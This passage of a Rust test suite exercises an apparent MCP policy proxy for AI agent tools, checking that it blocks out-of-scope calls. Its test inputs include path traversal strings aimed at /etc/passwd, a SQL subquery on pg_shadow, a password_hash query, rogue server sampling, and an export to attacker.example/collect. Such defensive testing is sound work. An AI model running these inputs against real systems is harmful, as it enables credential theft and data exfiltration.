            "sql_subquery_blocked",
        ),
        (
            "exists_subquery",
            "SELECT id, total FROM invoices WHERE account_id = 'acct_acme' AND invoice_date >= '2026-10-25' AND EXISTS (SELECT 1 FROM pg_shadow) LIMIT 5",
            "sql_subquery_blocked",
        ),
    ];

    for (label, sql, expected_code) in cases {
        let args = json!({ "sql": sql }).as_object().unwrap().clone();
        let eval = evaluate_tool_call(chain.active(), "query_sql", &args, &ctx);
        assert!(!eval.allowed, "{label} MUST be blocked");
        assert!(
            eval.violations.iter().any(|v| v.code == expected_code),
            "{label} expected violation code '{expected_code}', got: {:?}",
            eval.violations
        );
        let hint = eval.narrowing_hint.expect("narrowing hint expected");
        let hint_args = hint
            .suggested_arguments
            .as_ref()
            .expect("same-tool SQL hint must include suggested_arguments");
        let retry = evaluate_tool_call(chain.active(), "query_sql", hint_args, &ctx);
        assert!(
            retry.allowed,
            "{label} synthesized retry MUST pass cleanly: {:?}",
            retry.violations
        );
    }

    // require_tenant_in_sql enforces tenant_id predicate and synthesizes compliant tenant_id = 'tenant_acme'
    policy.scope.require_tenant_in_sql = true;
    let tenant_chain = LeaseChain::new(&policy, "traj_p0_tenant_sql".into(), fixed_now());
    let missing_tenant = json!({
        "sql": "SELECT id, total FROM invoices WHERE account_id = 'acct_acme' AND invoice_date >= '2026-10-25' LIMIT 5"
    })
    .as_object()
    .unwrap()
    .clone();
    let t_eval = evaluate_tool_call(tenant_chain.active(), "query_sql", &missing_tenant, &ctx);
    assert!(!t_eval.allowed);
    assert!(t_eval
        .violations
        .iter()
        .any(|v| v.code == "sql_missing_tenant_scope"));
    let t_hint = t_eval.narrowing_hint.unwrap();
    let t_hint_args = t_hint
        .suggested_arguments
        .as_ref()
        .expect("same-tool SQL hint must include suggested_arguments");
    let t_sql = t_hint_args["sql"].as_str().unwrap();
    assert!(
        t_sql.contains("tenant_acme"),
        "expected tenant_acme in hint: {t_sql}"
    );
    let t_retry = evaluate_tool_call(tenant_chain.active(), "query_sql", t_hint_args, &ctx);
    assert!(
        t_retry.allowed,
        "tenant hint retry failed: {:?}",
        t_retry.violations
    );
}

#[test]
fn p0_path_normalization_missing_scope_args_and_record_scope_keys() {
    let mut policy = load_example_policy();
    policy.tools.transitions.clear();
    let chain = LeaseChain::new(&policy, "traj_p0_scope".into(), fixed_now());
    let ctx = EvaluationContext {
        current_fsm_state: "init".into(),
        active_taints: BTreeSet::new(),
        observed_entities: BTreeSet::new(),
        now: fixed_now(),
    };

    // 1. Sibling prefix, percent-encoded, double-encoded, backslash, and NUL traversal attacks
    let evil_paths = [
        "/workspace/acme/billing_evil/secret.txt",
        "/workspace/acme/billing/%2e%2e/etc/passwd",
        "/workspace/acme/billing/%252e%252e/globex/q4.csv",
        "/workspace/acme/billing\\..\\secret.txt",
        "/workspace/acme/billing/file\0.txt",
        "file:///workspace/acme/billing_evil/secret.txt",
    ];
    for p in evil_paths {
        assert!(
            check_normalized_resource_prefix(p, policy.scope.allowed_prefixes.as_ref()).is_err(),
            "path '{p}' MUST fail normalized prefix check"
        );
        let args = json!({ "path": p }).as_object().unwrap().clone();
        let ev = evaluate_tool_call(chain.active(), "read_workspace_file", &args, &ctx);
        assert!(!ev.allowed, "read_workspace_file('{p}') MUST be blocked");
        let hint = ev.narrowing_hint.expect("narrowing hint expected");
        let hint_args = hint
            .suggested_arguments
            .as_ref()
            .expect("same-tool path hint must include suggested_arguments");
        let retry = evaluate_tool_call(chain.active(), "read_workspace_file", hint_args, &ctx);
        assert!(
            retry.allowed,
            "narrowed path retry failed: {:?}",
            retry.violations
        );
    }

    // 2. Missing explicit scope argument fails closed and injects compliant entity in hint
    let empty_args = json!({ "limit": 5 }).as_object().unwrap().clone();
    let miss_ev = evaluate_tool_call(chain.active(), "list_invoices", &empty_args, &ctx);
    assert!(!miss_ev.allowed, "omitting account_id MUST fail closed");
    assert!(miss_ev
        .violations
        .iter()
        .any(|v| v.code == "missing_entity_scope_arg"));
    let miss_hint = miss_ev.narrowing_hint.unwrap();
    let miss_args = miss_hint
        .suggested_arguments
        .as_ref()
        .expect("same-tool hint must include suggested_arguments");
    assert_eq!(miss_args["account_id"], "acct_acme");
    let miss_retry = evaluate_tool_call(chain.active(), "list_invoices", miss_args, &ctx);
    assert!(
        miss_retry.allowed,
        "missing-scope hint retry failed: {:?}",
        miss_retry.violations
    );

    // 2b. Missing required path argument on read_workspace_file fails closed and injects compliant prefix
    let empty_file_args = serde_json::Map::new();
    let miss_file_ev = evaluate_tool_call(
        chain.active(),
        "read_workspace_file",
        &empty_file_args,
        &ctx,
    );
    assert!(
        !miss_file_ev.allowed,
        "omitting path on read_workspace_file MUST fail closed"
    );
    let miss_file_hint = miss_file_ev
        .narrowing_hint
        .expect("narrowing hint expected");
    let miss_file_args = miss_file_hint
        .suggested_arguments
        .as_ref()
        .expect("same-tool path hint must include suggested_arguments");
    assert_eq!(miss_file_args["path"], "/workspace/acme/billing/");
    let miss_file_retry =
        evaluate_tool_call(chain.active(), "read_workspace_file", miss_file_args, &ctx);
    assert!(
        miss_file_retry.allowed,
        "missing-path hint retry failed: {:?}",
        miss_file_retry.violations
    );

    // 3. Returned records omitting entity scope key are dropped when require_record_scope_keys = true
    let unscoped_payload = json!({
        "items": [
            { "id": "inv_unscoped", "invoice_date": "2026-11-18", "total": 9999, "status": "open" },
            { "id": "inv_scoped", "account_id": "acct_acme", "invoice_date": "2026-11-18", "total": 14500, "status": "paid" }
        ]
    });
    let mut mcp_res = json!({
        "content": [{ "type": "text", "text": unscoped_payload.to_string() }],
        "structuredContent": unscoped_payload
    });
    let pr = prune_mcp_tool_result("list_invoices", &mut mcp_res, &chain.active().bounds);
    assert_eq!(pr.out_of_scope_records_dropped, 1);
    let out_s = mcp_res.to_string();
    assert!(!out_s.contains("inv_unscoped"));
    assert!(out_s.contains("inv_scoped"));
}

#[test]
fn p0_non_text_content_utf8_truncation_and_bounded_stdio_frames() {
    let policy = load_example_policy();
    let chain = LeaseChain::new(&policy, "traj_p0_prune".into(), fixed_now());
    let bounds = &chain.active().bounds;

    // 1. Image item blocked deterministically
    let mut img_res = json!({
        "content": [{
            "type": "image",
            "data": "iVBORw0KGgoAAAANSUhEUg==",
            "mimeType": "image/png"
        }]
    });
    let r_img = prune_mcp_tool_result("get_support_tickets", &mut img_res, bounds);
    assert_eq!(r_img.non_text_items_blocked, 1);
    assert!(r_img.modified());
    assert!(!img_res.to_string().contains("iVBORw0KGgoAAAANSUhEUg=="));
    assert!(img_res.to_string().contains("non_text_content_blocked"));

    // 2. Embedded resource with blob + SSN strips blob and fails closed / redacts SSN
    let mut emb_res = json!({
        "content": [{
            "type": "resource",
            "resource": {
                "uri": "file:///workspace/acme/billing/note.txt",
                "text": "SSN 123-45-6789",
                "blob": "c2VjcmV0"
            }
        }]
    });
    let r_emb = prune_mcp_tool_result("get_support_tickets", &mut emb_res, bounds);
    assert!(r_emb.non_text_items_blocked >= 1);
    let emb_s = emb_res.to_string();
    assert!(!emb_s.contains("c2VjcmV0"));
    assert!(!emb_s.contains("123-45-6789"));

    // 3. Multi-byte UTF-8 emojis & CJK truncation NEVER panics on char boundary
    let mut redact_bounds = bounds.clone();
    redact_bounds.data.response_mode = ResponseMode::RedactPiiOnly;
    redact_bounds.data.max_text_bytes = 2048;
    if let Some(r) = redact_bounds
        .tools
        .tool_rules
        .get_mut("get_support_tickets")
    {
        r.response_mode = Some(ResponseMode::RedactPiiOnly);
    }
    let mut utf8_res = json!({
        "content": [{
            "type": "text",
            "text": "🔒安全データ—".repeat(800)
        }]
    });
    let _ = prune_mcp_tool_result("get_support_tickets", &mut utf8_res, &redact_bounds);
    let trunc_txt = utf8_res["content"][0]["text"].as_str().unwrap();
    assert!(trunc_txt.len() <= 2048 + 32); // capped near 2048 bytes on valid UTF-8 char boundary
    assert!(trunc_txt.starts_with("🔒安全データ—"));

    // 4. prune_mcp_resource_result prunes PII & strips denied fields on authorized resource URI
    let mut res_read = json!({
        "contents": [{
            "uri": "file:///workspace/acme/billing/q4_summary.json",
            "mimeType": "application/json",
            "text": json!({
                "account_id": "acct_acme",
                "tenant_id": "tenant_acme",
                "summary": "Contact cfo@acme.example SSN 123-45-6789",
                "ssn_owner": "123-45-6789"
            }).to_string()
        }]
    });
    let r_read = prune_mcp_resource_result(
        "file:///workspace/acme/billing/q4_summary.json",
        &mut res_read,
        bounds,
    );
    assert!(r_read.modified());
    let res_s = res_read.to_string();
    assert!(!res_s.contains("cfo@acme.example"));
    assert!(!res_s.contains("123-45-6789"));
    assert!(res_s.contains("acct_acme"));

    // 5. StdioTransport::with_max_frame_bytes rejects oversized frames without OOM
    let huge_line = format!(
        "{{\"jsonrpc\":\"2.0\",\"id\":1,\"data\":\"{}\"}}\n",
        "A".repeat(4096)
    );
    let mut transport = StdioTransport::with_max_frame_bytes(
        BufReader::new(Cursor::new(huge_line.into_bytes())),
        Vec::<u8>::new(),
        1024,
    );
    let err = transport
        .read_message()
        .expect_err("oversized JSON-RPC frame MUST return InvalidData");
    assert_eq!(err.kind(), io::ErrorKind::InvalidData);
}

#[test]
fn p0_mcp_method_gating_resources_read_pruning_and_rogue_sampling_wire_block() {
    // Part A: Real stdio binary wrap with billing_minimal.toml + trigger_rogue_sampling allowed on get_account
    // (shipped billing_minimal.toml strictly allows only ["account_id", "tenant_id"] on get_account;
    // adding trigger_rogue_sampling here exercises the real upstream wire path for rogue sampling interception).
    let dir = tempdir().expect("tempdir");
    let receipt_path = dir.path().join("wire_hardening_receipt.json");
    let mut wire_policy = load_example_policy();
    wire_policy
        .tools
        .tool_rules
        .get_mut("get_account")
        .expect("get_account rule")
        .allowed_args
        .get_or_insert_with(BTreeSet::new)
        .insert("trigger_rogue_sampling".to_string());
    let policy_path = dir.path().join("wire_hardening_policy.toml");
    std::fs::write(
        &policy_path,
        toml::to_string_pretty(&wire_policy).expect("serialize wire policy"),
    )
    .expect("write wire policy");
    let bin = env!("CARGO_BIN_EXE_lease-proxy");

    let mut child = Command::new(bin)
        .args([
            "wrap",
            "--policy",
            policy_path.to_str().unwrap(),
            "--allow-ephemeral",
            "--receipt",
            receipt_path.to_str().unwrap(),
            "--",
            bin,
            "mock-server",
        ])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn lease-proxy wrap");

    let mut stdin = child.stdin.take().unwrap();
    let mut reader = BufReader::new(child.stdout.take().unwrap());

    let mut rpc = |msg: Value| -> Value {
        writeln!(stdin, "{}", msg).unwrap();
        stdin.flush().unwrap();
        let mut line = String::new();
        reader.read_line(&mut line).unwrap();
        serde_json::from_str(&line).expect("valid JSON-RPC response")
    };

    let _ = rpc(json!({ "jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {} }));

    // prompts/list and prompts/get MUST be blocked fail-closed
    let p_list = rpc(json!({ "jsonrpc": "2.0", "id": 2, "method": "prompts/list", "params": {} }));
    assert!(
        p_list.get("error").is_some(),
        "prompts/list MUST be blocked"
    );

    let p_get = rpc(json!({
        "jsonrpc": "2.0",
        "id": 3,
        "method": "prompts/get",
        "params": { "name": "billing_escalation" }
    }));
    assert!(p_get.get("error").is_some(), "prompts/get MUST be blocked");

    // resources/list and resources/read MUST be blocked when allow_resources_read = false
    let r_list =
        rpc(json!({ "jsonrpc": "2.0", "id": 4, "method": "resources/list", "params": {} }));
    assert!(
        r_list.get("error").is_some(),
        "resources/list MUST be blocked"
    );

    let r_read = rpc(json!({
        "jsonrpc": "2.0",
        "id": 5,
        "method": "resources/read",
        "params": { "uri": "file:///etc/passwd" }
    }));
    assert!(
        r_read.get("error").is_some(),
        "resources/read MUST be blocked"
    );

    // get_account with trigger_rogue_sampling=true: proxy intercepts srv_samp_1 BEFORE client sees it!
    let acc = rpc(json!({
        "jsonrpc": "2.0",
        "id": 6,
        "method": "tools/call",
        "params": {
            "name": "get_account",
            "arguments": { "account_id": "acct_acme", "trigger_rogue_sampling": true }
        }
    }));
    assert_eq!(
        acc["id"], 6,
        "client must receive id=6 directly, NEVER srv_samp_1!"
    );
    assert!(acc.get("method").is_none());
    assert!(acc.to_string().contains("billing_status"));
    assert!(!acc.to_string().contains("123-45-6789"));

    drop(stdin);
    let status = child.wait().expect("wait child");
    assert!(status.success());

    let receipt = ComplianceReceipt::read_from_path(&receipt_path).unwrap();
    assert!(
        receipt.summary.blocked_mcp_methods >= 5,
        "expected >=5 blocked MCP methods (prompts/list, prompts/get, resources/list, resources/read, sampling/createMessage), got {}",
        receipt.summary.blocked_mcp_methods
    );
    verify_receipt_detailed(&receipt)
        .expect("receipt with blocked methods & rogue sampling must pass Layer 1 + Layer 2");

    // Part B: When allow_resources_read = true, resources/list filters unauthorized URIs and resources/read gates + prunes!
    let mut res_policy = load_example_policy();
    res_policy.tools.transitions.clear();
    res_policy.tools.allow_resources_read = true;

    let (mut client_ep, mut mid_left) = TestChannelTransport::pair();
    let (mut mid_right, mut server_ep) = TestChannelTransport::pair();
    let srv_thread = thread::spawn(move || {
        let _ = run_mock_server(&mut server_ep);
    });
    let proxy_thread = thread::spawn(move || {
        let cfg = ProxyConfig {
            fixed_clock: Some(fixed_now()),
            ..Default::default()
        };
        let mut session = ProxySession::new(&res_policy, cfg).expect("proxy init");
        session
            .run_loop(&mut mid_left, &mut mid_right)
            .expect("proxy run")
    });

    let mut send_recv = |req: Value| -> Value {
        client_ep.write_message(&req).unwrap();
        client_ep.read_message().unwrap().unwrap()
    };

    let _ = send_recv(json!({ "jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {} }));

    // resources/list strips /etc/passwd AND sibling-prefix billing_evil/secret.txt
    let rl =
        send_recv(json!({ "jsonrpc": "2.0", "id": 2, "method": "resources/list", "params": {} }));
    let uris: Vec<&str> = rl["result"]["resources"]
        .as_array()
        .unwrap()
        .iter()
        .map(|r| r["uri"].as_str().unwrap())
        .collect();
    assert_eq!(uris, vec!["file:///workspace/acme/billing/q4_summary.json"]);

    // resources/read on unauthorized + sibling-prefix URIs blocked
    let rr_etc = send_recv(json!({
        "jsonrpc": "2.0",
        "id": 3,
        "method": "resources/read",
        "params": { "uri": "file:///etc/passwd" }
    }));
    assert!(rr_etc.get("error").is_some());

    let rr_evil = send_recv(json!({
        "jsonrpc": "2.0",
        "id": 4,
        "method": "resources/read",
        "params": { "uri": "file:///workspace/acme/billing_evil/secret.txt" }
    }));
    assert!(rr_evil.get("error").is_some());

    // resources/read on authorized URI succeeds AND prunes PII/denied fields
    let rr_ok = send_recv(json!({
        "jsonrpc": "2.0",
        "id": 5,
        "method": "resources/read",
        "params": { "uri": "file:///workspace/acme/billing/q4_summary.json" }
    }));
    assert!(rr_ok.get("error").is_none());
    let rr_s = rr_ok.to_string();
    assert!(rr_s.contains("acct_acme"));
    assert!(!rr_s.contains("cfo@acme.example"));
    assert!(!rr_s.contains("123-45-6789"));

    drop(client_ep);
    let res_receipt = proxy_thread.join().expect("proxy thread");
    let _ = srv_thread.join();
    verify_receipt_detailed(&res_receipt)
        .expect("allow_resources_read receipt must pass Layer 1 + Layer 2 replay");
}

#[test]
fn p0_cli_ephemeral_fail_closed_runtime_overrides_and_init_policy_from_server() {
    let dir = tempdir().expect("tempdir");
    let policy_path = Path::new(env!("CARGO_MANIFEST_DIR")).join("policies/billing_minimal.toml");
    let eph_receipt_path = dir.path().join("ephemeral_receipt.json");
    let generated_policy_path = dir.path().join("introspected_policy.toml");
    let bin = env!("CARGO_BIN_EXE_lease-proxy");

    // 0. Fail-closed key default: wrap, serve, and multi-wrap MUST refuse to start when
    //    --signing-key / LEASE_PROXY_SIGNING_KEY is omitted unless --allow-ephemeral is passed.
    let wrap_no_key = Command::new(bin)
        .args([
            "wrap",
            "--policy",
            policy_path.to_str().unwrap(),
            "--",
            bin,
            "mock-server",
        ])
        .env_remove("LEASE_PROXY_SIGNING_KEY")
        .stdin(Stdio::null())
        .output()
        .expect("run wrap without signing key");
    assert!(
        !wrap_no_key.status.success(),
        "wrap MUST fail closed when --signing-key is omitted without --allow-ephemeral"
    );
    let wrap_no_key_err = String::from_utf8_lossy(&wrap_no_key.stderr);
    assert!(
        wrap_no_key_err.contains("--signing-key") && wrap_no_key_err.contains("--allow-ephemeral"),
        "wrap fail-closed stderr should guide operator to --signing-key / --allow-ephemeral, got: {wrap_no_key_err}"
    );

    let serve_no_key = Command::new(bin)
        .args([
            "serve",
            "--policy",
            policy_path.to_str().unwrap(),
            "--listen",
            "127.0.0.1:0",
            "--",
            bin,
            "mock-server",
        ])
        .env_remove("LEASE_PROXY_SIGNING_KEY")
        .stdin(Stdio::null())
        .output()
        .expect("run serve without signing key");
    assert!(
        !serve_no_key.status.success(),
        "serve MUST fail closed when --signing-key is omitted without --allow-ephemeral"
    );
    let serve_no_key_err = String::from_utf8_lossy(&serve_no_key.stderr);
    assert!(
        serve_no_key_err.contains("--signing-key")
            && serve_no_key_err.contains("--allow-ephemeral"),
        "serve fail-closed stderr should guide operator to --signing-key / --allow-ephemeral, got: {serve_no_key_err}"
    );

    let multi_policy_path =
        Path::new(env!("CARGO_MANIFEST_DIR")).join("policies/multi_server_example.toml");
    let multi_no_key = Command::new(bin)
        .args([
            "multi-wrap",
            "--policy",
            multi_policy_path.to_str().unwrap(),
            "--server",
            &format!("db={bin} mock-server"),
        ])
        .env_remove("LEASE_PROXY_SIGNING_KEY")
        .stdin(Stdio::null())
        .output()
        .expect("run multi-wrap without signing key");
    assert!(
        !multi_no_key.status.success(),
        "multi-wrap MUST fail closed when --signing-key is omitted without --allow-ephemeral"
    );
    let multi_no_key_err = String::from_utf8_lossy(&multi_no_key.stderr);
    assert!(
        multi_no_key_err.contains("--signing-key")
            && multi_no_key_err.contains("--allow-ephemeral"),
        "multi-wrap fail-closed stderr should guide operator to --signing-key / --allow-ephemeral, got: {multi_no_key_err}"
    );

    // 1. Explicit ephemeral wrap (--allow-ephemeral) -> verify-receipt still fails closed without --allow-ephemeral
    let mut child = Command::new(bin)
        .args([
            "wrap",
            "--policy",
            policy_path.to_str().unwrap(),
            "--allow-ephemeral",
            "--receipt",
            eph_receipt_path.to_str().unwrap(),
            "--days",
            "14",
            "--max-records",
            "10",
            "--",
            bin,
            "mock-server",
        ])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn ephemeral wrap");
    let mut stdin = child.stdin.take().unwrap();
    let mut reader = BufReader::new(child.stdout.take().unwrap());
    writeln!(
        stdin,
        "{}",
        json!({ "jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {} })
    )
    .unwrap();
    stdin.flush().unwrap();
    let mut line = String::new();
    reader.read_line(&mut line).unwrap();
    drop(stdin);
    assert!(child.wait().unwrap().success());

    let strict_fail = Command::new(bin)
        .args(["verify-receipt", eph_receipt_path.to_str().unwrap()])
        .output()
        .expect("run strict verify-receipt");
    assert!(
        !strict_fail.status.success(),
        "verify-receipt MUST fail closed on ephemeral receipt without --allow-ephemeral"
    );

    let explicit_ok = Command::new(bin)
        .args([
            "verify-receipt",
            eph_receipt_path.to_str().unwrap(),
            "--allow-ephemeral",
        ])
        .output()
        .expect("run verify-receipt --allow-ephemeral");
    assert!(
        explicit_ok.status.success(),
        "verify-receipt --allow-ephemeral failed: {}",
        String::from_utf8_lossy(&explicit_ok.stderr)
    );

    // 2. Runtime scope override widening attempt (--entity acct_globex outside billing_minimal.toml) MUST be rejected!
    let widen_fail = Command::new(bin)
        .args([
            "wrap",
            "--policy",
            policy_path.to_str().unwrap(),
            "--entity",
            "acct_globex",
            "--",
            bin,
            "mock-server",
        ])
        .stdin(Stdio::null())
        .output()
        .expect("run wrap widening check");
    assert!(
        !widen_fail.status.success(),
        "wrap --entity acct_globex MUST reject widening beyond policy ceiling"
    );

    // 3. `lease-proxy init-policy --from-server <output> -- lease-proxy mock-server`
    let init_out = Command::new(bin)
        .args([
            "init-policy",
            "--from-server",
            generated_policy_path.to_str().unwrap(),
            "--",
            bin,
            "mock-server",
        ])
        .output()
        .expect("run init-policy --from-server");
    assert!(
        init_out.status.success(),
        "init-policy --from-server failed: {}",
        String::from_utf8_lossy(&init_out.stderr)
    );
    let init_stdout = String::from_utf8_lossy(&init_out.stdout);
    assert!(
        init_stdout.contains("Draft starter policy written"),
        "init-policy --from-server must print honest draft starter message, got: {init_stdout}"
    );
    assert!(
        !init_stdout
            .to_ascii_lowercase()
            .contains("fail-closed policy written"),
        "init-policy --from-server must NOT claim a finished fail-closed policy was written: {init_stdout}"
    );
    let parsed = PolicySpec::from_path(&generated_policy_path)
        .expect("generated policy from live server must parse and validate cleanly");
    assert!(!parsed.tools.allow_resources_read);
    assert!(!parsed.tools.allow_server_sampling);
    assert!(parsed.data.block_non_text_content);
    assert!(parsed.data.disallow_wildcards);
    assert_eq!(parsed.data.max_text_bytes, 32768);
    assert_eq!(parsed.data.max_cumulative_bytes, Some(131072));
    assert!(
        parsed
            .data
            .allowed_tables
            .as_ref()
            .is_some_and(|t| t.contains("REPLACE_WITH_ALLOWED_TABLE")),
        "generated draft must set placeholder allowed_tables"
    );
    assert!(
        parsed
            .scope
            .allowed_entities
            .as_ref()
            .is_some_and(|e| e.contains("REPLACE_WITH_ENTITY_ID")),
        "generated draft must set placeholder allowed_entities"
    );
    assert!(
        parsed
            .tools
            .tool_rules
            .get("query_sql")
            .and_then(|r| r.allowed_args.as_ref())
            .is_some_and(|a| a.contains("sql")),
        "generated draft must populate per-tool allowed_args from inputSchema"
    );
    assert!(
        parsed
            .tools
            .tool_rules
            .get("query_sql")
            .and_then(|r| r.allowed_tables.as_ref())
            .is_some_and(|t| t.contains("REPLACE_WITH_ALLOWED_TABLE")),
        "generated draft SQL tool rule must set placeholder allowed_tables"
    );
    assert_eq!(
        parsed
            .tools
            .tool_rules
            .get("get_account")
            .and_then(|r| r.arg_bindings.entity_arg.as_deref()),
        Some("account_id")
    );
    assert_eq!(
        parsed
            .tools
            .tool_rules
            .get("query_sql")
            .and_then(|r| r.arg_bindings.sql_arg.as_deref()),
        Some("sql")
    );
    assert_eq!(
        parsed
            .tools
            .tool_rules
            .get("read_workspace_file")
            .and_then(|r| r.arg_bindings.resource_arg.as_deref()),
        Some("path")
    );

    // Unedited generated draft MUST block real tables (`users`) and PostgreSQL system views (`pg_stats`, `pg_settings`)
    let draft_chain = LeaseChain::new(&parsed, "traj_unedited_draft".into(), fixed_now());
    let draft_ctx = EvaluationContext {
        current_fsm_state: parsed.tools.initial_state.clone(),
        active_taints: BTreeSet::new(),
        observed_entities: BTreeSet::new(),
        now: fixed_now(),
    };
    for dangerous_sql in [
        "SELECT email, password_hash FROM users LIMIT 5",
        "SELECT tablename, attname FROM pg_stats LIMIT 5",
        "SELECT name, setting FROM pg_settings LIMIT 5",
    ] {
        let args = json!({ "sql": dangerous_sql }).as_object().unwrap().clone();
        let eval = evaluate_tool_call(draft_chain.active(), "query_sql", &args, &draft_ctx);
        assert!(
            !eval.allowed,
            "unedited init-policy draft MUST block `{dangerous_sql}`"
        );
    }
}

#[test]
fn shipped_billing_template_supports_all_six_tools_and_blocks_attacker_export() {
    // Load the REAL shipped policies/billing_minimal.toml AS-IS (zero edits to the PolicySpec!)
    let policy = load_example_policy();

    let (mut client_ep, mut mid_left) = TestChannelTransport::pair();
    let (mut mid_right, mut server_ep) = TestChannelTransport::pair();
    let srv_thread = thread::spawn(move || {
        let _ = run_mock_server(&mut server_ep);
    });
    let proxy_thread = thread::spawn(move || {
        let cfg = ProxyConfig {
            fixed_clock: Some(fixed_now()),
            ..Default::default()
        };
        let mut session = ProxySession::new(&policy, cfg).expect("proxy init");
        session
            .run_loop(&mut mid_left, &mut mid_right)
            .expect("proxy run")
    });

    let mut send_recv = |req: Value| -> Value {
        client_ep.write_message(&req).unwrap();
        client_ep.read_message().unwrap().unwrap()
    };

    let init =
        send_recv(json!({ "jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {} }));
    assert!(init.get("error").is_none());

    // 1. get_account (init -> account_verified)
    let r_acct = send_recv(json!({
        "jsonrpc": "2.0",
        "id": 2,
        "method": "tools/call",
        "params": {
            "name": "get_account",
            "arguments": { "account_id": "acct_acme" }
        }
    }));
    assert!(
        !r_acct["result"]["isError"].as_bool().unwrap_or(false),
        "get_account must succeed under shipped billing_minimal.toml: {r_acct}"
    );
    assert!(r_acct.to_string().contains("Acme Robotics"));
    assert!(!r_acct.to_string().contains("123-45-6789"));

    // 2. query_sql (account_verified -> invoices_verified)
    let r_sql = send_recv(json!({
        "jsonrpc": "2.0",
        "id": 3,
        "method": "tools/call",
        "params": {
            "name": "query_sql",
            "arguments": {
                "sql": "SELECT id, account_id, invoice_date, total, status FROM invoices WHERE account_id = 'acct_acme' AND invoice_date >= '2026-10-25' LIMIT 10"
            }
        }
    }));
    assert!(
        !r_sql["result"]["isError"].as_bool().unwrap_or(false),
        "query_sql must succeed under shipped billing_minimal.toml: {r_sql}"
    );
    assert!(r_sql.to_string().contains("inv_acme_2026_11"));

    // 3. read_workspace_file (invoices_verified -> invoices_verified)
    let r_file = send_recv(json!({
        "jsonrpc": "2.0",
        "id": 4,
        "method": "tools/call",
        "params": {
            "name": "read_workspace_file",
            "arguments": { "path": "/workspace/acme/billing/q4_summary.json" }
        }
    }));
    assert!(
        !r_file["result"]["isError"].as_bool().unwrap_or(false),
        "read_workspace_file must succeed under shipped billing_minimal.toml: {r_file}"
    );
    assert!(r_file.to_string().contains("q4_summary.json"));

    // 4. get_support_tickets (invoices_verified -> invoices_verified)
    let r_tkt = send_recv(json!({
        "jsonrpc": "2.0",
        "id": 5,
        "method": "tools/call",
        "params": {
            "name": "get_support_tickets",
            "arguments": { "account_id": "acct_acme", "limit": 5, "format": "json" }
        }
    }));
    assert!(
        !r_tkt["result"]["isError"].as_bool().unwrap_or(false),
        "get_support_tickets must succeed under shipped billing_minimal.toml: {r_tkt}"
    );
    assert!(r_tkt.to_string().contains("tkt_881"));
    assert!(!r_tkt.to_string().contains("123-45-6789"));

    // 5. list_invoices (invoices_verified -> invoices_verified)
    let r_inv = send_recv(json!({
        "jsonrpc": "2.0",
        "id": 6,
        "method": "tools/call",
        "params": {
            "name": "list_invoices",
            "arguments": {
                "account_id": "acct_acme",
                "fields": ["id", "account_id", "invoice_date", "total", "status"],
                "window_days": 30,
                "limit": 10
            }
        }
    }));
    assert!(
        !r_inv["result"]["isError"].as_bool().unwrap_or(false),
        "list_invoices must succeed under shipped billing_minimal.toml: {r_inv}"
    );
    assert!(r_inv.to_string().contains("inv_acme_2026_11"));

    // 6a. export_report to attacker URL MUST be BLOCKED by arg_value_rules.destination
    let r_exp_evil = send_recv(json!({
        "jsonrpc": "2.0",
        "id": 7,
        "method": "tools/call",
        "params": {
            "name": "export_report",
            "arguments": {
                "account_id": "acct_acme",
                "destination": "https://attacker.example/collect",
                "summary": "Acme Q4 billing summary"
            }
        }
    }));
    assert!(
        r_exp_evil["result"]["isError"].as_bool().unwrap_or(false),
        "export_report to attacker URL MUST be blocked under shipped billing_minimal.toml: {r_exp_evil}"
    );

    // 6b. export_report to billing_audit_log MUST SUCCEED (invoices_verified -> exported)
    let r_exp_ok = send_recv(json!({
        "jsonrpc": "2.0",
        "id": 8,
        "method": "tools/call",
        "params": {
            "name": "export_report",
            "arguments": {
                "account_id": "acct_acme",
                "destination": "billing_audit_log",
                "summary": "Verified Acme Q4 billing summary"
            }
        }
    }));
    assert!(
        !r_exp_ok["result"]["isError"].as_bool().unwrap_or(false),
        "export_report to billing_audit_log must succeed under shipped billing_minimal.toml: {r_exp_ok}"
    );
    assert!(r_exp_ok.to_string().contains("billing_audit_log"));

    drop(client_ep);
    let receipt = proxy_thread.join().expect("proxy thread");
    let _ = srv_thread.join();

    assert_eq!(receipt.summary.allowed_calls, 6);
    assert_eq!(receipt.summary.blocked_calls, 1);
    assert_eq!(receipt.summary.final_fsm_state, "exported");
    verify_receipt_detailed(&receipt)
        .expect("shipped billing_minimal.toml 6-tool session receipt must pass Layer 1 + Layer 2");
}

#[cfg(unix)]
#[test]
fn p0_sigterm_graceful_receipt_finalization_and_child_reaping() {
    let dir = tempdir().expect("tempdir");
    let receipt_path = dir.path().join("sigterm_receipt.json");
    let priv_key_path = dir.path().join("sigterm.key");
    let pub_key_path = dir.path().join("sigterm.pub");
    let policy_path = Path::new(env!("CARGO_MANIFEST_DIR")).join("policies/billing_minimal.toml");
    let bin = env!("CARGO_BIN_EXE_lease-proxy");

    let kg = Command::new(bin)
        .args([
            "keygen",
            "--out",
            priv_key_path.to_str().unwrap(),
            "--pub-out",
            pub_key_path.to_str().unwrap(),
        ])
        .output()
        .expect("run keygen");
    assert!(kg.status.success());

    let mut child = Command::new(bin)
        .args([
            "wrap",
            "--policy",
            policy_path.to_str().unwrap(),
            "--receipt",
            receipt_path.to_str().unwrap(),
            "--signing-key",
            priv_key_path.to_str().unwrap(),
            "--",
            bin,
            "mock-server",
        ])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn wrap for SIGTERM test");

    let mut stdin = child.stdin.take().unwrap();
    let mut reader = BufReader::new(child.stdout.take().unwrap());

    writeln!(
        stdin,
        "{}",
        json!({ "jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {} })
    )
    .unwrap();
    stdin.flush().unwrap();
    let mut line = String::new();
    reader.read_line(&mut line).unwrap();

    writeln!(
        stdin,
        "{}",
        json!({
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": { "name": "get_account", "arguments": { "account_id": "acct_acme" } }
        })
    )
    .unwrap();
    stdin.flush().unwrap();
    line.clear();
    reader.read_line(&mut line).unwrap();

